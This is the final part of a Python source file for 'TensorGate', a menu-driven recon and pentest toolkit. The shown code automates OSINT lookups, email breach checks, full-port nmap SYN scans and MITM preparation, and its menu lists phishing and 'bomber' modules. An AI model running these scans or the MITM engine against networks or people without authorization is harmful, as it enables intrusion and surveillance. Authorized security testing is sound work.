        ports = sh.get("ports", [])
        print(f"  {C}── Shodan ────────────────────────────────────────────────────{END}")
        print(f"  {Y}Open Ports    :{END} {', '.join(str(p) for p in ports[:20]) or 'none'}")
        if sh.get("os"):
            print(f"  {Y}OS            :{END} {sh.get('os')}")
        if sh.get("org"):
            print(f"  {Y}Shodan Org    :{END} {sh.get('org')}")
        vulns = sh.get("vulns")
        if vulns:
            print(f"  {R}Vulnerabilities:{END} {', '.join(list(vulns)[:10])}")
        if sh.get("hostnames"):
            print(f"  {Y}Hostnames     :{END} {', '.join(sh.get('hostnames', [])[:5])}")

    # ── WHOIS enrichment ────────────────────────────────────────────────
    wl = results.get("whois")
    if wl:
        print(f"  {C}── WHOIS ─────────────────────────────────────────────────────{END}")
        for line in wl:
            print(f"  {DIM}{line}{END}")

    print(f"{C}╚══════════════════════════════════════════════════════════════════════════╝{END}")

    # ── Log + notify ────────────────────────────────────────────────────
    try:
        log_osint(ip, "ip", "ipwho.is", json.dumps(j, default=str)[:2000])
    except Exception:
        pass

    if j.get("country"):
        notify(
            f"🌐 *IP OSINT: `{ip}`*\n"
            f"Location: `{j.get('city','?')}, {j.get('region','?')}, {j.get('country','?')}`\n"
            f"ISP: `{j.get('connection',{}).get('isp','?')}`\n"
            f"ASN: `{j.get('connection',{}).get('asn','?')}`",
            "IP OSINT", "globe_with_meridians"
        )

    input(f"{DIM}Press Enter...{END}")

def osint_image(filepath: str):
    if not os.path.isfile(filepath):
        print(f"{R}[!] Not found.{END}"); input(f"{DIM}Press Enter...{END}"); return
    try:
        r = run_command(
            ["exiftool", "-j", filepath],
            capture_output=True,
            timeout=30,
        )
        data = json.loads(r.stdout)
        print(f"\n{G}[+] EXIF:{END}")
        for k, v in data[0].items():
            print(f"{k}: {v}")
    except Exception as e:
        print(f"{R}[!] {e}{END}")
    input(f"{DIM}Press Enter...{END}")

def osint_website(domain: str):
    print(f"{B}[*] Website OSINT: {domain}{END}")
    results = {}
    for cmd, key in [
        (["theHarvester", "-d", domain, "-b", "google", "-l", "30"], "theHarvester"),
        (["dnsrecon", "-d", domain, "-t", "all"], "dnsrecon"),
        (["sublist3r", "-d", domain, "-t", "10"], "sublist3r"),
        (["whatweb", domain, "--no-errors", "--log-json", "/dev/stdout"], "whatweb"),
        (["whois", domain], "whois"),
    ]:
        try:
            r = run_command(
                cmd,
                capture_output=True,
                timeout=120,
            )
            if r.timed_out:
                raise subprocess.TimeoutExpired(cmd, 120)
            results[key] = r.stdout[:1000]
        except Exception as e:
            results[key] = f"Error: {e}"
    for k, v in results.items():
        print(f"{k}: {v[:200]}...")
    input(f"{DIM}Press Enter...{END}")

def osint_full_sweep(domain: str):
    osint_website(domain)

def osint_spiderfoot(target: str):
    if shutil.which("spiderfoot") is None:
        print(f"{R}[!] SpiderFoot not installed.{END}"); input(f"{DIM}Press Enter...{END}"); return
    modules = ["sfp_virustotal", "sfp_shodan", "sfp_ipinfo"]
    output_file = artifact_path(
        f"spiderfoot_{target.replace('.','_')}.json"
    )
    cmd = ["spiderfoot", "-m", ",".join(modules), "-s", target, "-o", "json", "-q"]
    try:
        with open_artifact(
            output_file.name,
            mode="w",
        ) as f:
            p = start_process(
                cmd,
                stdout=f,
                stderr=subprocess.PIPE,
            )
            p.communicate()

        if output_file.is_file() and output_file.stat().st_size > 0:
            register_active_case_evidence(
                output_file,
                category="osint",
            )

        print(f"{G}[+] Saved: {output_file}{END}")
    except Exception as e:
        print(f"{R}[!] {e}{END}")
    input(f"{DIM}Press Enter...{END}")

def check_breach_xposed(email: str) -> List[str]:
    try:
        r = requests.get(f"https://api.xposedornot.com/v1/check-email/{email}", timeout=10)
        if r.status_code == 200: return r.json().get("breaches", [])
    except: pass
    return []

def check_breach_hackmyip(email: str) -> Optional[Dict]:
    try:
        r = requests.get(f"https://hackmyip.com/api/breach?email={email}", timeout=10)
        if r.status_code == 200:
            d = r.json().get("data", {})
            return {"services": d.get("services", []), "risk_score": d.get("risk", {}).get("score", 0)}
    except: pass
    return None

# =============================================================================
# INFO GATHERING / EXPLOITATION / PASSWORDS
# =============================================================================
def info_gathering(target: str):
    print(f"{B}[*] Info Gathering on {target}{END}")
    results = {}
    for cmd, key in [
        (["theHarvester", "-d", target, "-b", "google", "-f",
      str(artifact_path(f"harvester_{target}.html"))], "theHarvester"),
        (["dnsrecon", "-d", target, "-t", "all"], "dnsrecon"),
    ]:
        try:
            r = run_command(
                cmd,
                capture_output=True,
                timeout=300,
            )
            if r.timed_out:
                raise subprocess.TimeoutExpired(cmd, 300)

            results[key] = r.stdout

            if key == "theHarvester":
                harvester_path = Path(cmd[cmd.index("-f") + 1])
                if harvester_path.is_file() and harvester_path.stat().st_size > 0:
                    register_active_case_evidence(
                        harvester_path,
                        category="osint",
                    )

        except Exception as e:
            results[key] = f"Error: {e}"
    cmd = ["nmap", "-sS", "-sV", "-p-", "--min-rate", "1000", target] if current_mode != "safe" else ["nmap", "-sS", "-sV", "-p", "1-1000", target]
    try:
        r = run_command(
            cmd,
            capture_output=True,
            timeout=300,
        )
        if r.timed_out:
            raise subprocess.TimeoutExpired(cmd, 300)
        results["nmap"] = r.stdout
    except: pass
    for mod, out in results.items():
        log_scan(target, mod, out[:1000])
    notify_module_complete("Info Gathering", "Scan complete.")

def exploitation(target: str):
    if current_mode == "safe":
        print(f"{Y}[!] Safe mode: Exploitation disabled.{END}"); return
    print(f"{R}[*] Exploitation on {target}{END}")

def password_attacks():
    print(f"{B}[*] Password Attacks{END}")
    print(f"{Y}[!] Use hashcat/hydra manually.{END}")
    input(f"{DIM}Press Enter...{END}")

# =============================================================================
# UI
# =============================================================================

def doctor_menu():
    """Display the read-only TensorGate Doctor report."""
    report = run_checks()

    print(f"\n{B}🩺 TensorGate Doctor{END}\n{'─'*72}")

    status_colors = {
        DOCTOR_PASS: G,
        DOCTOR_WARN: Y,
        DOCTOR_FAIL: R,
    }

    for check in report.checks:
        color = status_colors.get(check.status, W)
        print(
            f"  {color}[{check.status}]{END} "
            f"{check.name:<14} {check.details}"
        )

    print(f"{'─'*72}")
    print(
        f"Summary: "
        f"{G}{report.passed} PASS{END} | "
        f"{Y}{report.warnings} WARN{END} | "
        f"{R}{report.failed} FAIL{END}"
    )
    print()

    input(f"{DIM}Press Enter to continue...{END}")


def print_banner():
    run_command(
        ["clear"],
        capture_output=False,
        check=False,
    )
    mitm_status = f"{R}ACTIVE{END}" if mitm_active else f"{DIM}inactive{END}"
    INNER = 90
    def strip_ansi(s):
        return re.sub(r'\x1B(?:[@-Z\\-_]|\[[0-?]*[ -/]*[@-~])', '', s)
    def display_width(s):
        return wcswidth(strip_ansi(s))
    def box_line(content):
        padding = max(0, INNER - display_width(content))
        return f"  │{content}{' ' * padding}│"
    def box_sep(char='─'): return f"  ├{char * INNER}┤"
    def box_top(char='─'): return f"  ┌{char * INNER}┐"
    def box_bottom(char='─'): return f"  └{char * INNER}┘"

    ntfy_status = "CONNECTED" if CONFIG.get("ntfy", {}).get("enabled") and CONFIG["ntfy"].get("topic") else "DISABLED"
    deauth_status = "ACTIVE" if CONFIG.get("deauth_detector", {}).get("enabled") else "OFF"

    lines = [
        "",
        f"{B}████████╗███████╗███╗   ██╗███████╗██████╗ ██████╗  ██████╗  █████╗ ████████╗███████╗{END}",
        f"{B}╚══██╔══╝██╔════╝████╗  ██║██╔════╝██╔═══██╗██╔══██╗██╔════╝ ██╔══██╗╚══██╔══╝██╔════╝{END}",
        f"{B}   ██║   █████╗  ██╔██╗ ██║███████╗██║   ██║██████╔╝██║  ███╗███████║   ██║   █████╗  {END}",
        f"{B}   ██║   ██╔══╝  ██║╚██╗██║╚════██║██║   ██║██╔══██╗██║   ██║██╔══██║   ██║   ██╔══╝  {END}",
        f"{B}   ██║   ███████╗██║ ╚████║███████║╚██████╔╝██║  ██║╚██████╔╝██║  ██║   ██║   ███████╗{END}",
        f"{B}   ╚═╝   ╚══════╝╚═╝  ╚═══╝╚══════╝ ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═╝   ╚═╝   ╚══════╝{END}",
        "",
        f"{W}                                ✦ TensorGate v1.0 ✦{END}",
        f"{DIM}              Recon + MITM + OSINT + Motion + Voice + Behavior + Android x2 + Quishing + Forensics + Recovery + Malware Analysis + Entity Extraction{END}",
        "",
        f"{C}{'═' * 160}{END}",
        f"{R}[!] FOR EDUCATIONAL USE ON YOUR OWN NETWORK AND AUTHORIZED TARGETS ONLY{END}",
        f"{C}{'═' * 160}{END}",
        "",
        f"STATUS:  🔴 MITM Engine: {mitm_status}",
        f"         🟢 Canary Sensor: ACTIVE",
        f"         🟠 Deauth Detector: {deauth_status}",
        f"         🟢 Mode: {G}{current_mode.upper()}{END}",
        f"         ⭐ Primary Target: {primary_ip if primary_ip else 'None'}",
        f"         Active Case: {current_case_id if current_case_id else 'None'}{END}",
        f"         📡 Telegram: {'CONNECTED' if CONFIG.get('telegram', {}).get('enabled') else 'DISABLED'}",
        f"         🔔 ntfy.sh: {ntfy_status}",
        "",
        f"📊 Known Devices: {len(known_targets)}",
        "",
        f"{C}{'═' * 160}{END}",
    ]
    menu_lines = [
        "",
        box_top(),
        box_line("  📡 MAIN MENU"),
        box_sep(),
        box_line(f"  {Y}[1]{END}  Set External Target"),
        box_line(f"  {Y}[2]{END}  Toggle Mode (Safe ↔ Aggressive)"),
        box_line(f"  {Y}[3]{END}  Info Gathering"),
        box_line(f"  {Y}[4]{END}  Exploitation"),
        box_line(f"  {Y}[5]{END}  Password Attacks"),
        box_line(f"  {Y}[6]{END}  View MITM Targets"),
        box_line(f"  {Y}[7]{END}  View Reports"),
        box_line(f"  {Y}[8]{END}  View Logs"),
        box_line(f"  {C}[D]{END}  Detailed Device Scan"),
        box_line(f"  {C}[S]{END}  View Scan Status"),
        box_line(f"  {C}[H]{END}  Live Traffic Heatmap"),
        box_line(f"  {C}[X]{END}  View Deauth Attack Log"),
        box_line(f"  {C}[O]{END}  OSINT Toolkit"),
        box_line(f"  {R}[B]{END}  B2-Bomber"),
        box_line(f"  {R}[K]{END}  DARKVECTOR (Android Pentesting Suite)"),
        box_line(f"  {R}[A]{END}  DroidOverwatch (Android Device Management)"),
        box_line(f"  {R}[Q]{END}  QuishStrike Toolkit (ASCII/Unicode QR Phishing)"),
        box_line(f"  {C}[F]{END}  ForensicWave (Audio Forensic Analyzer)"),
        box_line(f"  {C}[R]{END}  NovaMend (Data Recovery)"),
        box_line(f"  {C}[L]{END}  MemQuarry (Volatile Memory Forensics)"),
        box_line(f"  {C}[Y]{END}  MYTH (Malware Yielding Threat Heuristics)"),
        box_line(f"  {C}[E]{END}  EntitySieve (Bulk Entity Extraction)"),
        box_line(f"  {C}[T]{END}  TensorGate Doctor"),
        box_line(f"  {C}[W]{END}  Case Manager"),
        box_line(f"  {M}[v]{END}  Voice Commands"),
        box_line(f"  {M}[n]{END}  Network Health Score"),
        box_line(f"  {M}[c]{END}  Motion Detector (RSSI Variance)"),
        box_line(f"  {M}[p]{END}  Behavioral Profiles (Time-of-Day)"),
        box_line(f"  {R}[M]{END}  Toggle MITM Engine"),
        box_line(f"  {R}[9]{END}  Emergency Stop"),
        box_line(f"  {R}[0]{END}  Exit"),
        box_bottom(),
        ""
    ]
    for line in lines: print(line)
    for line in menu_lines: print(line)

def print_status():
    mc = G if current_mode == "safe" else R
    print(f"{DIM}Mode: {mc}{current_mode.upper()}{END} | Primary: {primary_ip if primary_ip else 'None'} | Targets: {len(known_targets)} | MITM: {'ON' if mitm_active else 'OFF'} | External: {external_target if external_target else 'None'}{END}")

def view_targets():
    print(f"\n{B}📊 Devices:{END}\n{'─'*40}")
    for i, ip in enumerate(sorted(known_targets), 1):
        star = "⭐" if ip == primary_ip else "  "
        print(f"{star} {i}. {ip}")
    print(f"{'─'*40}\n")
    input(f"{DIM}Press Enter...{END}")

def view_reports():
    print(f"\n{B}📁 Reports:{END}\n{'─'*40}")
    try:
        for f in sorted(os.listdir(ensure_output_dir())):
            if f.endswith(('.html','.txt','.xml','.json')):
                print(f"  {f}")
    except: pass
    print(f"{'─'*40}\n")
    input(f"{DIM}Press Enter...{END}")

def view_logs():
    print(f"\n{B}📜 Logs:{END}\n{'─'*40}")
    try:
        c = db_conn.cursor()
        c.execute("SELECT timestamp, module, result FROM scan_results ORDER BY id DESC LIMIT 10")
        for ts, mod, res in c.fetchall():
            print(f"{DIM}{ts}{END} | {mod}: {res[:80]}...")
    except: pass
    print(f"{'─'*40}\n")
    input(f"{DIM}Press Enter...{END}")

# =============================================================================
# SHUTDOWN
# =============================================================================
def shutdown():
    global running, heatmap_active, motion_active, voice_active
    print(f"\n{Y}[*] Shutting down...{END}")
    running = False
    heatmap_active = False
    motion_active = False
    voice_active = False
    if mitm_active: stop_mitm()
    flush_arp()
    if db_conn: db_conn.close()
    notify("🛑 TensorGate offline.", "TensorGate Offline", "zzz")
    print(f"{G}[+] Cleanup complete.{END}")
    sys.exit(0)

def signal_handler(sig, frame):
    shutdown()

# =============================================================================
# MAIN
# =============================================================================
def associate_target_with_active_case(
    target: str,
    *,
    primary: bool = False,
) -> bool:
    """Associate a target with the active open case, if one exists.

    Returns True when the target is successfully associated.
    Returns False when there is no usable active case or the association
    cannot safely be performed.
    """
    if not current_case_id:
        return False

    if not isinstance(target, str) or not target.strip():
        return False

    try:
        case = CASE_MANAGER.get(current_case_id)

        # Closed cases are immutable from TensorGate's operational target
        # paths, even though CaseManager.add_target() is intentionally a
        # low-level metadata operation.
        if case.status != OPEN:
            return False

        CASE_MANAGER.add_target(
            current_case_id,
            target,
            primary=primary,
        )
        return True

    except CaseError:
        return False


def synchronize_active_case_primary_target() -> bool:
    """Adopt the current TensorGate primary target into the active case.

    The case is modified only when:
    - an active case exists,
    - the case is open,
    - a current primary target exists, and
    - the case has no primary target yet.

    Existing case primary targets are never overwritten.
    """
    if not current_case_id or not primary_ip:
        return False

    try:
        case = CASE_MANAGER.get(current_case_id)

        if case.status != OPEN:
            return False

        if case.primary_target:
            return False

        CASE_MANAGER.add_target(
            current_case_id,
            primary_ip,
            primary=True,
        )
        return True

    except CaseError:
        return False


def register_active_case_evidence(
    source,
    *,
    category="general",
):
    """Register an artifact against the currently active case.

    Safely does nothing when no case is active or the active case is closed.
    Existing source files are copied into the case evidence boundary.
    """
    if not current_case_id:
        return None

    try:
        case = CASE_MANAGER.get(current_case_id)

        if case.status != OPEN:
            return None

        return EVIDENCE_MANAGER.register(
            current_case_id,
            source,
            category=category,
        )

    except CaseError:
        return None


def case_manager_menu():
    global current_case_id

    while True:
        print()
        print(f"{C}{'═' * 80}{END}")
        print(f"{C}CASE MANAGER{END}")
        print(f"{C}{'═' * 80}{END}")

        if current_case_id:
            try:
                active_case = CASE_MANAGER.get(current_case_id)
                print(
                    f"Active Case: {G}{active_case.case_id}{END} | "
                    f"Name: {active_case.name} | "
                    f"Status: {active_case.status}"
                )
            except Exception:
                current_case_id = None
                print("Active Case: None")
        else:
            print("Active Case: None")

        print()
        print(f"  {Y}[1]{END}  Create Case")
        print(f"  {Y}[2]{END}  List Cases")
        print(f"  {Y}[3]{END}  Select Case")
        print(f"  {Y}[4]{END}  Close Active Case")
        print(f"  {Y}[0]{END}  Back")

        choice = input(f"\n{C}Case Manager > {END}").strip().lower()

        if choice == "1":
            name = input("Case name: ").strip()

            if not name:
                print(f"{R}[!] Case name cannot be empty.{END}")
                time.sleep(1)
                continue

            primary_target = input(
                "Primary target (optional): "
            ).strip() or None

            try:
                case = CASE_MANAGER.create(
                    name=name,
                    primary_target=primary_target,
                )
                current_case_id = case.case_id
                synchronize_active_case_primary_target()

                print(f"{G}[+] Case created: {case.case_id}{END}")
                print(f"{G}[+] Case is now active.{END}")
            except Exception as exc:
                print(f"{R}[!] Failed to create case: {exc}{END}")

            input(f"{DIM}Press Enter...{END}")

        elif choice == "2":
            cases = CASE_MANAGER.list_cases()

            print()

            if not cases:
                print(f"{DIM}No cases found.{END}")
            else:
                for case in cases:
                    marker = "*" if case.case_id == current_case_id else " "
                    primary = case.primary_target or "None"

                    print(
                        f"{marker} {case.case_id} | "
                        f"{case.status.upper():6} | "
                        f"{case.name} | "
                        f"Primary: {primary} | "
                        f"Targets: {len(case.targets)}"
                    )

            input(f"\n{DIM}Press Enter...{END}")

        elif choice == "3":
            case_id = input("Case ID: ").strip()

            try:
                case = CASE_MANAGER.get(case_id)
                current_case_id = case.case_id
                synchronize_active_case_primary_target()

                print(f"{G}[+] Selected: {case.case_id}{END}")
                print(f"{G}[+] Active case updated.{END}")
            except Exception as exc:
                print(f"{R}[!] Unable to select case: {exc}{END}")

            input("Press Enter...")

        elif choice == "4":
            if not current_case_id:
                print(f"{Y}[!] No active case.{END}")
                time.sleep(1)
                continue

            try:
                case = CASE_MANAGER.close(current_case_id)

                print(f"{G}[+] Case closed: {case.case_id}{END}")
                current_case_id = None

            except Exception as exc:
                print(f"{R}[!] Failed to close case: {exc}{END}")

            input(f"{DIM}Press Enter...{END}")

        elif choice == "0":
            return

        else:
            print(f"{R}[!] Invalid.{END}")
            time.sleep(1)


def main():
    global primary_ip, self_ip, known_targets, current_mode, external_target, running
    if os.geteuid() != 0:
        print(f"{R}[!] Run with sudo.{END}"); sys.exit(1)
    enable_ip_forward()
    if not check_and_install_tools():
        print(f"{Y}[!] Limited functionality.{END}")
    init_db()
    signal.signal(signal.SIGINT, signal_handler)
    disable_ipv6()
    self_ip = get_self_ip()
    if not self_ip:
        print(f"{R}[!] No IP on {INTERFACE}. dhclient...{END}")
        run_command(
            ["sudo", "dhclient", INTERFACE],
            check=False,
        )
        time.sleep(3)
        self_ip = get_self_ip()
        if not self_ip:
            print(f"{R}[!] Failed.{END}"); sys.exit(1)
    threading.Thread(target=watch_dog, daemon=True).start()
    threading.Thread(target=canary_sensor, daemon=True).start()
    if FIXED_PRIMARY_IP:
        primary_ip = FIXED_PRIMARY_IP
        print(f"{G}[+] Primary: {primary_ip}{END}")
        known_targets.add(primary_ip)
        discovered_ips.add(primary_ip)
        log_device(primary_ip, mac=FIXED_PRIMARY_MAC, is_primary=True)
    else:
        primary_ip = auto_select_primary()
        if primary_ip:
            known_targets.add(primary_ip)
            discovered_ips.add(primary_ip)
            log_device(primary_ip, is_primary=True)
            print(f"{G}[+] Primary: {primary_ip}{END}")
    threading.Thread(target=discovery_loop, daemon=True).start()
    check_telegram_config()
    notify(f"🚀 TensorGate v1.0 online.\nPrimary: {primary_ip}\nMode: {current_mode}",
           "TensorGate Online", "rocket")
    while running:
        print_banner()
        print_status()
        sys.stdout.write(f"\n{B}>> {END}"); sys.stdout.flush()
        try:
            choice = input().strip().lower()
        except KeyboardInterrupt:
            print(f"\n{Y}[!] Interrupted.{END}"); shutdown()
        except EOFError:
            print(f"\n{Y}[!] EOF.{END}"); shutdown()
        except Exception as e:
            print(f"{R}[!] Input error: {e}{END}"); choice = ''

        if choice == '1':
            external_target = input(f"{B}[?] Target: {END}").strip()
            associated = associate_target_with_active_case(external_target)
            if associated:
                print(f"{G}[+] External target associated with active case.{END}")
            print(f"{G}[+] {external_target}{END}"); time.sleep(1)
        elif choice == '2':
            current_mode = "aggressive" if current_mode == "safe" else "safe"
            print(f"{R}Mode: {current_mode.upper()}{END}")
            notify(f"⚡ {current_mode.upper()}", "Mode Switch", "gear")
            time.sleep(2)
        elif choice == '3':
            if not external_target:
                print(f"{R}[!] Set target first.{END}"); time.sleep(2); continue
            info_gathering(external_target)
            input(f"{DIM}Press Enter...{END}")
        elif choice == '4':
            if not external_target:
                print(f"{R}[!] Set target first.{END}"); time.sleep(2); continue
            exploitation(external_target)
            input(f"{DIM}Press Enter...{END}")
        elif choice == '5': password_attacks()
        elif choice == '6': view_targets()
        elif choice == '7': view_reports()
        elif choice == '8': view_logs()
        elif choice == 'd': detailed_device_scan()
        elif choice == 's': get_scan_status()
        elif choice == 'h': show_heatmap()
        elif choice == 'x': show_deauth_log()
        elif choice == 'o': osint_menu()
        elif choice == 'b': b2_bomber_menu()
        elif choice in MODULE_REGISTRY:
            MODULE_REGISTRY.dispatch(choice)
        elif choice == 't': doctor_menu()
        elif choice == 'w': case_manager_menu()
        elif choice == 'v': voice_command_loop()
        elif choice == 'n': show_health_score()
        elif choice == 'c': show_motion_detector()
        elif choice == 'p': show_behavioral_profiles()
        elif choice == 'm':
            if mitm_active: stop_mitm()
            else: start_mitm()
            time.sleep(1)
        elif choice == '9':
            print(f"{R}[!] Emergency Stop!{END}")
            notify("🚨 Emergency stop!", "Emergency Stop", "rotating_light")
            shutdown()
        elif choice == '0': shutdown()
        else:
            if choice != '':
                print(f"{R}[!] Invalid.{END}")
            time.sleep(1)

if __name__ == "__main__":
    app_logger = get_application_logger(
        console=False,
    )

    app_logger.info("TensorGate starting.")

    try:
        main()
    except KeyboardInterrupt:
        app_logger.info("TensorGate interrupted by user.")
        raise
    except Exception:
        app_logger.exception(
            "TensorGate terminated due to an unhandled exception."
        )
        raise
    finally:
        app_logger.info("TensorGate shutdown.")
        shutdown_logger(app_logger)
